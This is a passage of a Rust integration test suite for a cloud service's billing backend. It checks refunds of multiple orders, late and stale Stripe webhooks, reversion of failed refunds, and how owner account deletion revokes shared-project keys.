                     VALUES (?1, ?2, ?3, 1, 'active', 'user', ?4)",
                    params![uid, email, pw, earlier_str],
                )
                .unwrap();
                conn.execute(
                    "INSERT INTO memberships (user_id, status, expires_at, updated_at)
                     VALUES (?1, 'active', ?2, ?3)",
                    params![uid, exp_730, now_str],
                )
                .unwrap();
                conn.execute(
                    "INSERT INTO relay_quotas (user_id, included_remaining_bytes, topup_remaining_bytes, total_used_bytes, updated_at)
                     VALUES (?1, ?2, ?2, 0, ?3)",
                    params![uid, db::ONE_TB_BYTES * 2, now_str],
                )
                .unwrap();
            }

            // Orders for usr_fresh
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_fr_m1', 'usr_fresh', 'membership_annual_15usd', 1500, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![earlier_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_fr_m2', 'usr_fresh', 'membership_annual_15usd', 1500, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_fr_t1', 'usr_fresh', 'relay_topup_1tb_3usd', 300, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![earlier_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_fr_t2', 'usr_fresh', 'relay_topup_1tb_3usd', 300, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![now_str],
            )
            .unwrap();

            // Orders + buggy 0006 over-bound legacy ledger rows for usr_buggy0006
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_bug_m1', 'usr_buggy0006', 'membership_annual_15usd', 1500, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![earlier_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_bug_m2', 'usr_buggy0006', 'membership_annual_15usd', 1500, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_bug_t1', 'usr_buggy0006', 'relay_topup_1tb_3usd', 300, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![earlier_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_bug_t2', 'usr_buggy0006', 'relay_topup_1tb_3usd', 300, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO membership_grants (grant_id, user_id, order_id, days, included_bytes, included_remaining_bytes, status, granted_at, revoked_at)
                 VALUES ('mgr_legacy_usr_buggy0006', 'usr_buggy0006', 'ord_bug_m2', 730, ?1, ?1, 'active', ?2, NULL)",
                params![db::ONE_TB_BYTES * 2, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO quota_topup_batches (batch_id, user_id, order_id, initial_bytes, remaining_bytes, consumed_bytes, status, created_at, revoked_at)
                 VALUES ('bat_legacy_usr_buggy0006', 'usr_buggy0006', 'ord_bug_t2', ?1, ?1, 0, 'active', ?2, NULL)",
                params![db::ONE_TB_BYTES * 2, now_str],
            )
            .unwrap();
        }

        // Reopen runs backfill + fixed 0006 + 0007 unlink!
        let db_reopened = CloudDb::open(&db_path).unwrap();
        {
            let conn = db_reopened.conn.lock().unwrap();
            for gid in ["mgr_legacy_usr_fresh", "mgr_legacy_usr_buggy0006"] {
                let oid: Option<String> = conn
                    .query_row(
                        "SELECT order_id FROM membership_grants WHERE grant_id = ?1",
                        params![gid],
                        |r| r.get(0),
                    )
                    .unwrap();
                assert_eq!(oid, None, "{gid} must stay/become unlinked for multi-order user");
            }
            for bid in ["bat_legacy_usr_fresh", "bat_legacy_usr_buggy0006"] {
                let oid: Option<String> = conn
                    .query_row(
                        "SELECT order_id FROM quota_topup_batches WHERE batch_id = ?1",
                        params![bid],
                        |r| r.get(0),
                    )
                    .unwrap();
                assert_eq!(oid, None, "{bid} must stay/become unlinked for multi-order user");
            }
        }

        let state = CloudState::new(
            db_reopened,
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_allow_mock_checkout_fallback(true);
        let state_ref = state.clone();
        let (base, handle) = spawn_cloud_with_state(state).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let login_fresh: serde_json::Value = client
            .post(format!("{base}/v1/auth/login"))
            .json(&serde_json::json!({ "email": "fresh@r10multi.test", "password": "password123" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tok_fresh = login_fresh["access_token"].as_str().unwrap().to_string();

        // Refund LATEST membership order -> preserves 365d / 1TB
        let r_m2 = client
            .post(format!("{base}/v1/admin/orders/ord_fr_m2/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(r_m2.status(), StatusCode::OK);
        let me_after_m2: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok_fresh)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_after_m2["is_paid_member"], true);
        assert_eq!(me_after_m2["relay_included_bytes"], db::ONE_TB_BYTES);

        // Refund EARLIER membership order -> revokes remaining 365d / 1TB cleanly
        let r_m1 = client
            .post(format!("{base}/v1/admin/orders/ord_fr_m1/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(r_m1.status(), StatusCode::OK);
        let me_after_m1: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok_fresh)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_after_m1["is_paid_member"], false);
        assert_eq!(me_after_m1["relay_included_bytes"], 0);

        // Refund LATEST topup order -> preserves 1TB; refund EARLIER topup -> 0
        let r_t2 = client
            .post(format!("{base}/v1/admin/orders/ord_fr_t2/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(r_t2.status(), StatusCode::OK);
        let me_after_t2: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok_fresh)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_after_t2["relay_topup_bytes"], db::ONE_TB_BYTES);

        let r_t1 = client
            .post(format!("{base}/v1/admin/orders/ord_fr_t1/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(r_t1.status(), StatusCode::OK);
        let me_after_t1: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok_fresh)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_after_t1["relay_topup_bytes"], 0);

        // Runtime guard verification: even if a legacy multi-year/multi-TB row is STILL bound to `order_id`
        // at refund time, refunding the bound order decrements strictly 365d / 1TB and clears `order_id = NULL`!
        let (uid_rt, tok_rt) = register_and_pay(&client, &base, "runtime@r10multi.test", false).await;
        {
            let conn = state_ref.db.conn.lock().unwrap();
            conn.execute(
                "INSERT INTO memberships (user_id, status, expires_at, updated_at) VALUES (?1, 'active', ?2, ?3)",
                params![uid_rt, exp_730, now_str],
            )
            .unwrap();
            conn.execute(
                "UPDATE relay_quotas SET included_remaining_bytes = ?2, topup_remaining_bytes = ?2 WHERE user_id = ?1",
                params![uid_rt, db::ONE_TB_BYTES * 2],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_rt_m1', ?1, 'membership_annual_15usd', 1500, 'USD', 0, 'paid', 'sandbox', ?2, ?2)",
                params![uid_rt, earlier_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_rt_m2', ?1, 'membership_annual_15usd', 1500, 'USD', 0, 'paid', 'sandbox', ?2, ?2)",
                params![uid_rt, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_rt_t1', ?1, 'relay_topup_1tb_3usd', 300, 'USD', 0, 'paid', 'sandbox', ?2, ?2)",
                params![uid_rt, earlier_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_rt_t2', ?1, 'relay_topup_1tb_3usd', 300, 'USD', 0, 'paid', 'sandbox', ?2, ?2)",
                params![uid_rt, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO membership_grants (grant_id, user_id, order_id, days, included_bytes, included_remaining_bytes, status, granted_at, revoked_at)
                 VALUES (?1, ?2, 'ord_rt_m2', 730, ?3, ?3, 'active', ?4, NULL)",
                params![format!("mgr_legacy_{uid_rt}"), uid_rt, db::ONE_TB_BYTES * 2, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO quota_topup_batches (batch_id, user_id, order_id, initial_bytes, remaining_bytes, consumed_bytes, status, created_at, revoked_at)
                 VALUES (?1, ?2, 'ord_rt_t2', ?3, ?3, 0, 'active', ?4, NULL)",
                params![format!("bat_legacy_{uid_rt}"), uid_rt, db::ONE_TB_BYTES * 2, now_str],
            )
            .unwrap();
        }

        // Refund bound latest order `ord_rt_m2` and `ord_rt_t2` -> decrements to 365d/1TB + 1TB and unlinks order_id
        assert_eq!(
            client
                .post(format!("{base}/v1/admin/orders/ord_rt_m2/refund"))
                .header("X-Admin-Secret", "admin_sec")
                .send()
                .await
                .unwrap()
                .status(),
            StatusCode::OK
        );
        assert_eq!(
            client
                .post(format!("{base}/v1/admin/orders/ord_rt_t2/refund"))
                .header("X-Admin-Secret", "admin_sec")
                .send()
                .await
                .unwrap()
                .status(),
            StatusCode::OK
        );
        let me_rt_mid: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok_rt)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_rt_mid["is_paid_member"], true);
        assert_eq!(me_rt_mid["relay_included_bytes"], db::ONE_TB_BYTES);
        assert_eq!(me_rt_mid["relay_topup_bytes"], db::ONE_TB_BYTES);

        // Refund earlier orders `ord_rt_m1` and `ord_rt_t1` -> revokes remaining 365d/1TB + 1TB cleanly
        assert_eq!(
            client
                .post(format!("{base}/v1/admin/orders/ord_rt_m1/refund"))
                .header("X-Admin-Secret", "admin_sec")
                .send()
                .await
                .unwrap()
                .status(),
            StatusCode::OK
        );
        assert_eq!(
            client
                .post(format!("{base}/v1/admin/orders/ord_rt_t1/refund"))
                .header("X-Admin-Secret", "admin_sec")
                .send()
                .await
                .unwrap()
                .status(),
            StatusCode::OK
        );
        let me_rt_done: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok_rt)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_rt_done["is_paid_member"], false);
        assert_eq!(me_rt_done["relay_included_bytes"], 0);
        assert_eq!(me_rt_done["relay_topup_bytes"], 0);

        handle.abort();
    }

    #[tokio::test]
    async fn s1_owner_account_deletion_bumps_key_epoch_and_revokes_pubkey() {
        let (_dir, state, base, handle) = spawn_cloud("s1-owner-del-collab").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (owner_uid, owner_tok) = register_and_pay(&client, &base, "owner@s1collab.test", true).await;
        let (collab_uid, collab_tok) = register_and_pay(&client, &base, "collab@s1collab.test", true).await;

        let sp_resp: serde_json::Value = client
            .post(format!("{base}/v1/shared-projects"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "name": "S1 Owner Delete Space" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let sp_id = sp_resp["shared_project_id"].as_str().unwrap().to_string();
        assert_eq!(sp_resp["key_epoch"], 1);

        assert_eq!(
            invite_and_accept_member(
                &client,
                &base,
                &sp_id,
                &owner_tok,
                "collab@s1collab.test",
                &collab_tok
            )
            .await,
            StatusCode::OK
        );

        // Owner and collaborator both register device public keys via rendezvous
        let owner_pub = "OWNER_ED25519_PUBKEY_BASE64_TEST==";
        let collab_pub = "COLLAB_ED25519_PUBKEY_BASE64_TEST==";
        let rdz_owner = client
            .post(format!("{base}/v1/shared-projects/{sp_id}/rendezvous"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({
                "node_id": "node_owner_1",
                "direct_addrs": ["192.168.1.10:9000"],
                "public_key_b64": owner_pub
            }))
            .send()
            .await
            .unwrap();
        assert!(rdz_owner.status().is_success());

        let rdz_collab = client
            .post(format!("{base}/v1/shared-projects/{sp_id}/rendezvous"))
            .bearer_auth(&collab_tok)
            .json(&serde_json::json!({
                "node_id": "node_collab_1",
                "direct_addrs": ["192.168.1.11:9000"],
                "public_key_b64": collab_pub
            }))
            .send()
            .await
            .unwrap();
        assert!(rdz_collab.status().is_success());

        // Before deletion: collaborator sees key_epoch=1 and owner's pubkey in /members
        let before_members: serde_json::Value = client
            .get(format!("{base}/v1/shared-projects/{sp_id}/members"))
            .bearer_auth(&collab_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(before_members["key_epoch"], 1);
        assert_eq!(before_members["members"].as_array().unwrap().len(), 2);
        assert!(before_members["members"]
            .as_array()
            .unwrap()
            .iter()
            .any(|m| m["user_id"] == owner_uid && m["public_key_b64"] == owner_pub));

        // Owner deletes account
        let del_resp = client
            .delete(format!("{base}/v1/account"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "password": "password123", "confirm": "DELETE" }))
            .send()
            .await
            .unwrap();
        assert_eq!(del_resp.status(), StatusCode::OK);

        // After deletion: key_epoch increments to 2 AND owner's pubkey disappears from /members & /rendezvous!
        let after_members: serde_json::Value = client
            .get(format!("{base}/v1/shared-projects/{sp_id}/members"))
            .bearer_auth(&collab_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(after_members["key_epoch"], 2);
        let members_arr = after_members["members"].as_array().unwrap();
        assert_eq!(members_arr.len(), 1);
        assert_eq!(members_arr[0]["user_id"], collab_uid);
        assert!(!members_arr.iter().any(|m| m["user_id"] == owner_uid));
        assert!(!members_arr
            .iter()
            .any(|m| m["public_key_b64"].as_str() == Some(owner_pub)));

        let after_rdz: serde_json::Value = client
            .post(format!("{base}/v1/shared-projects/{sp_id}/rendezvous"))
            .bearer_auth(&collab_tok)
            .json(&serde_json::json!({
                "node_id": "node_collab_1",
                "direct_addrs": ["192.168.1.11:9000"]
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(after_rdz["key_epoch"], 2);
        let peers_arr = after_rdz["peers"].as_array().unwrap();
        assert_eq!(peers_arr.len(), 1);
        assert_eq!(peers_arr[0]["user_id"], collab_uid);

        // Verify owner's DB row has public_key_b64 cleared and node_id emptied
        {
            let conn = state.db.conn.lock().unwrap();
            let (pk, nid): (Option<String>, String) = conn
                .query_row(
                    "SELECT public_key_b64, node_id FROM shared_project_members
                     WHERE shared_project_id = ?1 AND user_id = ?2",
                    params![sp_id, owner_uid],
                    |r| Ok((r.get(0)?, r.get(1)?)),
                )
                .unwrap();
            assert_eq!(pk, None);
            assert_eq!(nid, "");
        }

        handle.abort();
    }

    #[tokio::test]
    async fn s2_late_paid_webhook_for_deleted_user_reconciles_without_reactivating() {
        let (_dir, state, base, handle) = spawn_cloud("s2-late-paid-deleted").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let now_ts = Utc::now().timestamp();

        let (uid, tok) = register_and_pay(&client, &base, "latepay@deleted.test", true).await;

        // Create pending renewal membership + pending top-up orders BEFORE deleting account
        let chk_mem: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "stripe" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ord_mem = chk_mem["order_id"].as_str().unwrap().to_string();

        let chk_top: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "relay_topup_1tb_3usd", "provider": "sandbox" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ord_top = chk_top["order_id"].as_str().unwrap().to_string();

        // User permanently deletes account (revokes initial membership & zeros quotas)
        let del_resp = client
            .delete(format!("{base}/v1/account"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "password": "password123", "confirm": "DELETE" }))
            .send()
            .await
            .unwrap();
        assert_eq!(del_resp.status(), StatusCode::OK);

        // Late Stripe checkout.session.completed webhook arrives for membership order
        let stripe_ev = serde_json::to_vec(&serde_json::json!({
            "id": "evt_s2_late_paid_1",
            "type": "checkout.session.completed",
            "data": {
                "object": {
                    "id": "cs_s2_late_1",
                    "payment_status": "paid",
                    "payment_intent": "pi_s2_late_1",
                    "amount_total": 1500,
                    "currency": "usd",
                    "metadata": { "order_id": ord_mem }
                }
            }
        }))
        .unwrap();
        let stripe_resp = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &stripe_ev))
            .header("Content-Type", "application/json")
            .body(stripe_ev)
            .send()
            .await
            .unwrap();
        assert_eq!(stripe_resp.status(), StatusCode::OK);
        let stripe_json: serde_json::Value = stripe_resp.json().await.unwrap();
        assert_eq!(stripe_json["activated"], false);

        // Late internal HMAC webhook arrives for top-up order
        settle_order_internal(&client, &base, &ord_top, Some("sb_s2_late_top")).await;

        // Verify accounting reconciliation recorded BOTH paid orders + audit logs,
        // while membership and relay quota entitlements were NEVER reactivated!
        {
            let conn = state.db.conn.lock().unwrap();
            let (mem_status, mem_trade): (String, Option<String>) = conn
                .query_row(
                    "SELECT status, provider_trade_no FROM billing_orders WHERE order_id = ?1",
                    params![ord_mem],
                    |r| Ok((r.get(0)?, r.get(1)?)),
                )
                .unwrap();
            assert_eq!(mem_status, "paid");
            assert_eq!(mem_trade.as_deref(), Some("pi_s2_late_1"));

            let top_status: String = conn
                .query_row(
                    "SELECT status FROM billing_orders WHERE order_id = ?1",
                    params![ord_top],
                    |r| r.get(0),
                )
                .unwrap();
            assert_eq!(top_status, "paid");

            let active_grants_cnt: i64 = conn
                .query_row(
                    "SELECT COUNT(*) FROM membership_grants WHERE user_id = ?1 AND status = 'active'",
                    params![uid],
                    |r| r.get(0),
                )
                .unwrap();
            assert_eq!(active_grants_cnt, 0);

            let late_grant_cnt: i64 = conn
                .query_row(
                    "SELECT COUNT(*) FROM membership_grants WHERE order_id = ?1",
                    params![ord_mem],
                    |r| r.get(0),
                )
                .unwrap();
            assert_eq!(late_grant_cnt, 0);

            let batches_cnt: i64 = conn
                .query_row(
                    "SELECT COUNT(*) FROM quota_topup_batches WHERE user_id = ?1",
                    params![uid],
                    |r| r.get(0),
                )
                .unwrap();
            assert_eq!(batches_cnt, 0);

            assert!(!db::is_user_active_paid_member(&conn, &uid).unwrap());

            let (inc, top): (i64, i64) = conn
                .query_row(
                    "SELECT included_remaining_bytes, topup_remaining_bytes FROM relay_quotas WHERE user_id = ?1",
                    params![uid],
                    |r| Ok((r.get(0)?, r.get(1)?)),
                )
                .unwrap();
            assert_eq!(inc, 0);
            assert_eq!(top, 0);

            let audit_cnt: i64 = conn
                .query_row(
                    "SELECT COUNT(*) FROM admin_audit_logs
                     WHERE action = 'billing.paid_after_account_deleted'
                       AND target_id IN (?1, ?2)",
                    params![ord_mem, ord_top],
                    |r| r.get(0),
                )
                .unwrap();
            assert_eq!(audit_cnt, 2);
        }

        handle.abort();
    }

    #[tokio::test]
    async fn s3_stripe_refund_updated_failed_and_canceled_revert_refund_pending_to_paid() {
        let (_dir, state, base, handle) = spawn_cloud("s3-refund-failed-revert").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let now_ts = Utc::now().timestamp();

        let (_uid, tok) = register_and_pay(&client, &base, "s3refund@pay.test", false).await;

        let chk: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "stripe" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let order_id = chk["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &order_id, Some("pi_s3_refund_1")).await;

        // Place order into `refund_pending` as occurs when Stripe returns async pending refund
        {
            let conn = state.db.conn.lock().unwrap();
            conn.execute(
                "UPDATE billing_orders
                 SET status = 'refund_pending',
                     refund_channel_status = 'pending',
                     refund_provider_id = 're_s3_pending_1'
                 WHERE order_id = ?1",
                params![order_id],
            )
            .unwrap();
        }

        // Stripe `refund.updated` with status="failed" cleanly reverts `refund_pending` -> `paid`
        let failed_ev = serde_json::to_vec(&serde_json::json!({
            "id": "evt_s3_ref_failed_1",
            "type": "refund.updated",
            "data": {
                "object": {
                    "id": "re_s3_pending_1",
                    "status": "failed",
                    "amount": 1500,
                    "payment_intent": "pi_s3_refund_1"
                }
            }
        }))
        .unwrap();
        let failed_resp = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &failed_ev))
            .header("Content-Type", "application/json")
            .body(failed_ev)
            .send()
            .await
            .unwrap();
        assert_eq!(failed_resp.status(), StatusCode::OK);
        let failed_json: serde_json::Value = failed_resp.json().await.unwrap();
        assert_eq!(failed_json["action"], "refund_failed_reverted");
        assert_eq!(failed_json["reverted"], true);
        assert_eq!(failed_json["order_id"], order_id);

        {
            let conn = state.db.conn.lock().unwrap();
            let (st, ch_st, ref_id): (String, Option<String>, Option<String>) = conn
                .query_row(
                    "SELECT status, refund_channel_status, refund_provider_id
                     FROM billing_orders WHERE order_id = ?1",
                    params![order_id],
                    |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?)),
                )
                .unwrap();
            assert_eq!(st, "paid");
            assert_eq!(ch_st.as_deref(), Some("failed"));
            assert_eq!(ref_id.as_deref(), Some("re_s3_pending_1"));
        }

        // Membership remains active because refund failed
        let me_ok: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_ok["is_paid_member"], true);

        // Also test `status = "canceled"` reverting `refund_pending` -> `paid`
        {
            let conn = state.db.conn.lock().unwrap();
            conn.execute(
                "UPDATE billing_orders
                 SET status = 'refund_pending',
                     refund_channel_status = 'pending',
                     refund_provider_id = 're_s3_pending_2'
                 WHERE order_id = ?1",
                params![order_id],
            )
            .unwrap();
        }
        let canceled_ev = serde_json::to_vec(&serde_json::json!({
            "id": "evt_s3_ref_canceled_1",
            "type": "refund.updated",
            "data": {
                "object": {
                    "id": "re_s3_pending_2",
                    "status": "canceled",
                    "amount": 1500,
                    "payment_intent": "pi_s3_refund_1"
                }
            }
        }))
        .unwrap();
        let canceled_json: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &canceled_ev))
            .header("Content-Type", "application/json")
            .body(canceled_ev)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(canceled_json["action"], "refund_failed_reverted");
        assert_eq!(canceled_json["reverted"], true);

        {
            let conn = state.db.conn.lock().unwrap();
            let (st, ch_st): (String, Option<String>) = conn
                .query_row(
                    "SELECT status, refund_channel_status FROM billing_orders WHERE order_id = ?1",
                    params![order_id],
                    |r| Ok((r.get(0)?, r.get(1)?)),
                )
                .unwrap();
            assert_eq!(st, "paid");
            assert_eq!(ch_st.as_deref(), Some("canceled"));
        }

        // Finally confirm that a late `failed` webhook NEVER regresses an already-`refunded` order
        let ok_ev = serde_json::to_vec(&serde_json::json!({
            "id": "evt_s3_ref_ok_1",
            "type": "refund.updated",
            "data": {
                "object": {
                    "id": "re_s3_ok_1",
                    "status": "succeeded",
                    "amount": 1500,
                    "payment_intent": "pi_s3_refund_1"
                }
            }
        }))
        .unwrap();
        let ok_json: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &ok_ev))
            .header("Content-Type", "application/json")
            .body(ok_ev)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(ok_json["action"], "refunded");

        let late_fail_ev = serde_json::to_vec(&serde_json::json!({
            "id": "evt_s3_ref_late_fail",
            "type": "refund.updated",
            "data": {
                "object": {
                    "id": "re_s3_pending_1",
                    "status": "failed",
                    "amount": 1500,
                    "payment_intent": "pi_s3_refund_1"
                }
            }
        }))
        .unwrap();
        let late_fail_json: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &late_fail_ev))
            .header("Content-Type", "application/json")
            .body(late_fail_ev)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(late_fail_json["action"], "refund_failed_reverted");
        assert_eq!(late_fail_json["reverted"], false);

        {
            let conn = state.db.conn.lock().unwrap();
            let st: String = conn
                .query_row(
                    "SELECT status FROM billing_orders WHERE order_id = ?1",
                    params![order_id],
                    |r| r.get(0),
                )
                .unwrap();
            assert_eq!(st, "refunded");
        }

        handle.abort();
    }

    #[tokio::test]
    async fn n40_stale_failed_refund_webhook_does_not_revert_newer_pending_attempt() {
        let (_dir, state, base, handle) = spawn_cloud("n40-stale-failed-webhook").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let now_ts = Utc::now().timestamp();

        let (_uid, tok) = register_and_pay(&client, &base, "n40@pay.test", false).await;
        let chk: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "stripe" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let order_id = chk["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &order_id, Some("pi_n40_1")).await;

        // Newer refund attempt `re_2` is actively in `refund_pending`
        {
            let conn = state.db.conn.lock().unwrap();
            conn.execute(
                "UPDATE billing_orders
                 SET status = 'refund_pending',
                     refund_request_id = 'ref_n40_attempt_2',
                     refund_channel_status = 'pending',
                     refund_provider_id = 're_n40_2'
                 WHERE order_id = ?1",
                params![order_id],
            )
            .unwrap();
        }

        // Stale failed webhook for earlier attempt `re_1` arrives -> MUST NOT revert `re_2` or overwrite provider ID!
        let stale_ev = serde_json::to_vec(&serde_json::json!({
            "id": "evt_n40_stale_1",
            "type": "refund.updated",
            "data": {
                "object": {
                    "id": "re_n40_1",
                    "status": "failed",
                    "amount": 1500,
                    "payment_intent": "pi_n40_1"
                }
            }
        }))
        .unwrap();
        let stale_resp: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &stale_ev))
            .header("Content-Type", "application/json")
            .body(stale_ev)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(stale_resp["action"], "refund_failed_reverted");
        assert_eq!(stale_resp["reverted"], false);

        {
            let conn = state.db.conn.lock().unwrap();
            let (st, ch_st, prov_id): (String, Option<String>, Option<String>) = conn
                .query_row(
                    "SELECT status, refund_channel_status, refund_provider_id
                     FROM billing_orders WHERE order_id = ?1",
                    params![order_id],
                    |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?)),
                )
                .unwrap();
            assert_eq!(st, "refund_pending", "stale failed webhook MUST NOT flip re_2 back to paid");
            assert_eq!(ch_st.as_deref(), Some("pending"));
            assert_eq!(
                prov_id.as_deref(),
                Some("re_n40_2"),
                "stale failed webhook MUST NOT overwrite re_2 with re_1"
            );

            // Durable failure tombstone `failed_re:re_n40_1` MUST be recorded with amount_cents = 0
            let tomb_amt: i64 = conn
                .query_row(
                    "SELECT amount_cents FROM billing_refund_events
                     WHERE refund_key = 'failed_re:re_n40_1' AND order_id = ?1",
                    params![order_id],
                    |r| r.get(0),
                )
                .unwrap();
            assert_eq!(tomb_amt, 0);
        }

        // Duplicate redelivery of stale `re_n40_1` while a fresh attempt has `refund_provider_id = NULL`
        // MUST also NOT revert the fresh attempt!
        {
            let conn = state.db.conn.lock().unwrap();
            conn.execute(
                "UPDATE billing_orders SET refund_provider_id = NULL WHERE order_id = ?1",
                params![order_id],
            )
            .unwrap();
        }
        let stale_dup_ev = serde_json::to_vec(&serde_json::json!({
            "id": "evt_n40_stale_dup",
            "type": "refund.updated",
            "data": {
                "object": {
                    "id": "re_n40_1",
